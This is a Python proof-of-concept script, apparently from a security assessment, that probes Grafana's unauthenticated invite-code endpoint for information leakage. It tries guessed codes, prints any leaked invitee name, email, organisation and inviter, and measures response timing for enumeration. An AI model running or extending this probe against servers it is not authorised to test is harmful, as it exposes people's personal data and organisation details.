#!/usr/bin/env python3
"""
VULN-009: Grafana Invite Code Information Leakage & Brute Force
Grafana v12.1.0 - /api/user/invite/:code leaks org info without auth

DEFENSIVE USE ONLY - For testing your own Grafana instances.
"""

import requests
import string
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def test_invite_enumeration(base_url):
    """Test invite code endpoint for information leakage"""
    print("=== Grafana Invite Code Enumeration PoC ===\n")

    # Test with known patterns
    test_codes = [
        "test123",
        "admin",
        "invite",
        "a" * 30,
    ]

    print("[*] Testing invite code endpoint behavior...")
    for code in test_codes:
        r = requests.get(
            f"{base_url}/api/user/invite/{code}",
            verify=False,
        )
        print(f"  Code: {code[:20]}... -> HTTP {r.status_code}", end="")
        if r.status_code == 200:
            data = r.json()
            print(f" [!] VALID INVITE FOUND!")
            print(f"      Name: {data.get('name', 'N/A')}")
            print(f"      Email: {data.get('email', 'N/A')}")
            print(f"      Org: {data.get('orgName', 'N/A')}")
            print(f"      Invited By: {data.get('invitedBy', 'N/A')}")
        elif r.status_code == 404:
            print(f" - Invalid code (404)")
        else:
            print(f" - {r.text[:50]}")

    print("\n[*] Timing analysis (checking for valid vs invalid code response time)...")
    import time

    times_valid_format = []
    times_invalid_format = []

    for _ in range(5):
        # Short code (invalid format)
        start = time.time()
        requests.get(f"{base_url}/api/user/invite/abc", verify=False)
        times_invalid_format.append(time.time() - start)

        # Correct length code (valid format, but likely invalid)
        start = time.time()
        requests.get(f"{base_url}/api/user/invite/{'a' * 30}", verify=False)
        times_valid_format.append(time.time() - start)

    avg_invalid = sum(times_invalid_format) / len(times_invalid_format)
    avg_valid = sum(times_valid_format) / len(times_valid_format)

    print(f"  Average response time (short code): {avg_invalid*1000:.1f}ms")
    print(f"  Average response time (30-char code): {avg_valid*1000:.1f}ms")

    if abs(avg_valid - avg_invalid) > 0.05:
        print(f"  [!] Timing difference detected: {abs(avg_valid - avg_invalid)*1000:.1f}ms")
        print(f"  [!] Potential for timing-based enumeration")
    else:
        print(f"  [OK] No significant timing difference")


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python3 invite_bruteforce.py <grafana_url>")
        sys.exit(1)

    test_invite_enumeration(sys.argv[1])
